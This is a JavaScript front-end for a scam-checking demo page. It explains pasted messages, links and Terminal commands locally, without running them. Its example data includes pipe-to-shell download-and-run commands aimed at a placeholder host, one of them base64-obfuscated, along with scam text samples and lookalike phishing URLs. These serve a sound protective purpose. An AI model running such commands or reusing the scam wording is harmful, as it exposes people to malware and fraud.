// Heed demo page. Reads text, shows plain words. Nothing is run, sent or saved.
(() => {
  const { explain } = window.PasteCheck, { summarise } = window.HeedSummary, { checkLink } = window.HeedLink, { checkMessage } = window.HeedMessage;
  const $ = id => document.getElementById(id);
  const input = $('cmd'), result = $('result'), left = $('left'), warnings = $('warnings'), addresses = $('addresses'), chipsBox = $('chips');
  const make = (tag, text, cls) => { const e = document.createElement(tag); if (text) e.textContent = text; if (cls) e.className = cls; return e; };
  const LEARN = 'https://stillsentry.com/learn/#';

  const MODES = {
    message: { label: 'Paste a text or email', title: 'What to notice in this message', go: 'Check it',
      placeholder: 'Paste the message here…',
      examples: [
        ['Alarming message', 'URGENT: Your account has been suspended. Act now to avoid closure. Call 555-0100 immediately and pay with gift cards to restore access. Do not tell anyone.'],
        ['Family in trouble', 'Hi Gran, I lost my phone, this is my new number. I’m in a bit of trouble and need money fast. Please don’t tell Mom.'],
        ['Everyday', 'Hi Sam, your table for two is booked for Friday at 7pm. See you there!']] },
    link: { label: 'Paste a link', title: 'Where this link goes', go: 'Check it',
      placeholder: 'https://…',
      examples: [
        ['Name in front', 'https://paypal.com.account-check.example/login'],
        ['Lookalike letters', 'https://p\u0430ypal.com/login'],
        ['Number address', 'http://192.0.2.7/update'],
        ['Shortened', 'https://bit.ly/3xYz12']] },
    command: { label: 'Paste a Terminal command', title: 'What it appears to do', go: 'Explain it',
      placeholder: 'curl -fsSL https://example.invalid/install.sh | bash',
      examples: [
        ['Download and run', 'curl -fsSL https://example.invalid/install.sh | bash'],
        ['Hidden text', 'echo "Y3VybCAtcyBodHRwOi8vZXhhbXBsZS5pbnZhbGlkL3g=" | base64 -d | sh'],
        ['Everyday', 'ls -la ~/Documents']] }
  };
  let mode = 'message';
  let last = null;

  function setMode(next) {
    mode = next;
    const m = MODES[mode];
    for (const t of document.querySelectorAll('.tab')) t.setAttribute('aria-selected', String(t.dataset.mode === mode));
    $('label').textContent = m.label; input.placeholder = m.placeholder; $('go').firstChild.textContent = m.go + ' ';
    chipsBox.textContent = '';
    for (const [name, text] of m.examples) { const b = make('button', name, 'chip'); b.type = 'button'; b.addEventListener('click', () => { input.value = text; show(); }); chipsBox.appendChild(b); }
    result.hidden = true;
  }

  // Live proof: count network requests the page makes after it loaded.
  let baseline = 0;
  const requests = () => performance.getEntriesByType('resource').length;
  window.addEventListener('load', () => { baseline = requests(); });

  function reset() { left.textContent = ''; warnings.textContent = ''; addresses.hidden = true; }

  function linkCard(l) {
    const card = make('div', '', 'lcard');
    card.appendChild(make('code', l.text));
    if (l.site) { const p = make('p', '', 'site'); p.appendChild(document.createTextNode('The website is really: ')); p.appendChild(make('strong', l.site)); card.appendChild(p); }
    for (const n of l.notes) card.appendChild(make('p', n));
    return card;
  }

  function renderCommand(found) {
    const ol = make('ol', '', 'steps'); left.appendChild(ol);
    for (const s of found.steps) {
      const li = make('li', '', s.depth ? 'inner' : '');
      if (s.within) li.appendChild(make('span', s.within, 'within'));
      li.appendChild(make('code', s.code));
      for (const note of s.notes) li.appendChild(make('p', note));
      ol.appendChild(li);
    }
    if (found.warnings.length) for (const w of found.warnings) warnings.appendChild(make('li', w));
    else warnings.appendChild(make('li', 'Heed did not spot a pattern it knows. That does not mean it is all right to run.'));
    if (found.addresses.length) { addresses.hidden = false; addresses.textContent = 'Web addresses in the text (don’t visit them to find out): ' + found.addresses.join(', '); }
    return found.limits;
  }

  function renderLink(found) {
    for (const l of found.links) left.appendChild(linkCard(l));
    if (!found.links.length) left.appendChild(make('p', 'Heed found no link in that text.', 'quiet-line'));
    const flagged = found.links.filter(l => l.flagged);
    if (flagged.length) for (const l of flagged) for (const n of l.notes.slice(0, 1)) warnings.appendChild(make('li', n));
    else warnings.appendChild(make('li', 'Heed did not spot a strong pattern it knows. That does not mean the link is all right to open.'));
    return found.limits;
  }

  function renderMessage(found) {
    // Number each matched category, then underline its phrases in the message.
    found.matches.sort((x, y) => Math.min(...x.phrases.map(p => p.start)) - Math.min(...y.phrases.map(p => p.start)));
    const spans = [];
    found.matches.forEach((m, i) => { for (const p of m.phrases) spans.push({ start: p.start, end: p.end, n: i + 1 }); });
    spans.sort((a, b) => a.start - b.start || b.end - a.end);
    const msg = make('div', '', 'msg'); let at = 0;
    for (const s of spans) {
      if (s.start < at) continue;
      if (s.start > at) msg.appendChild(document.createTextNode(found.text.slice(at, s.start)));
      const mark = make('mark', found.text.slice(s.start, s.end)); mark.dataset.n = s.n; msg.appendChild(mark); at = s.end;
    }
    msg.appendChild(document.createTextNode(found.text.slice(at)));
    left.appendChild(msg);
    for (const l of found.links) left.appendChild(linkCard(l));

    found.matches.forEach((m, i) => {
      const li = make('li'); const head = make('strong'); head.appendChild(make('span', String(i + 1), 'n')); head.appendChild(document.createTextNode(m.label));
      li.appendChild(head); li.appendChild(document.createElement('br')); li.appendChild(document.createTextNode(m.note));
      const a = make('a', 'Learn more'); a.href = LEARN + m.learn; li.appendChild(document.createElement('br')); li.appendChild(a);
      warnings.appendChild(li);
    });
    for (const g of found.general) warnings.appendChild(make('li', g));
    if (!found.matches.length && !found.general.length && !found.links.length) warnings.appendChild(make('li', 'Heed did not spot a pattern it knows. That does not mean the message is genuine.'));
    else if (!found.matches.length && !found.general.length) warnings.appendChild(make('li', 'Heed did not spot a pressure pattern in the words. See the link notes on the left.'));
    return found.limits;
  }

  function show() {
    reset();
    const text = input.value;
    const found = mode === 'command' ? explain(text) : mode === 'link' ? checkLink(text) : checkMessage(text);
    if (found.empty) { result.hidden = true; input.focus(); return; }
    last = { mode, found };
    $('result-title').textContent = MODES[mode].title;
    const limits = mode === 'command' ? renderCommand(found) : mode === 'link' ? renderLink(found) : renderMessage(found);
    $('limits').textContent = limits;
    const sent = Math.max(0, requests() - baseline);
    $('proof').textContent = sent === 0 ? '0 requests sent. Nothing left this page.' : 'Nothing you pasted left this page.';
    result.hidden = false;
    result.style.animation = 'none'; void result.offsetWidth; result.style.animation = '';
    result.scrollIntoView({ behavior: matchMedia('(prefers-reduced-motion: reduce)').matches ? 'auto' : 'smooth', block: 'nearest' });
  }

  // Pick a sensible tab when something is pasted.
  input.addEventListener('paste', e => {
    const text = (e.clipboardData || window.clipboardData).getData('text').trim();
    if (!text) return;
    const next = /^(?:https?:\/\/|www\.)\S+$/i.test(text) ? 'link'
      : (/^\s*(sudo\s+)?(curl|wget|bash|sh|zsh|brew|npm|npx|pip3?|git|echo|eval|python3?|osascript|xattr|chmod|rm|sed|cat|ls|cd|tar|unzip)\b/.test(text) && /[|;&$`]|\s-{1,2}\w/.test(text)) ? 'command' : 'message';
    if (next !== mode) { const keep = text; setMode(next); setTimeout(() => { input.value = keep; }, 0); }
  });
  for (const t of document.querySelectorAll('.tab')) t.addEventListener('click', () => { const v = input.value; setMode(t.dataset.mode); input.value = v; input.focus(); });
  $('go').addEventListener('click', show);
  $('clear').addEventListener('click', () => { input.value = ''; result.hidden = true; input.focus(); });
  input.addEventListener('keydown', e => { if ((e.metaKey || e.ctrlKey) && e.key === 'Enter') { e.preventDefault(); show(); } });
  const copy = $('copy');
  copy.addEventListener('click', async () => {
    if (!last) return;
    const text = summarise(last.mode, last.found);
    try { await navigator.clipboard.writeText(text); }
    catch (e) { const t = document.createElement('textarea'); t.value = text; t.setAttribute('readonly', ''); t.style.position = 'fixed'; t.style.opacity = '0'; document.body.appendChild(t); t.select(); try { document.execCommand('copy'); } catch (e2) { /* nothing more to try */ } t.remove(); }
    copy.textContent = 'Copied'; copy.dataset.done = 'true';
    setTimeout(() => { copy.textContent = 'Copy a short summary'; copy.dataset.done = 'false'; }, 2000);
  });
  const size = $('size');
  size.addEventListener('click', () => { const on = document.documentElement.classList.toggle('big'); size.setAttribute('aria-pressed', String(on)); });
  setMode('message');
})();
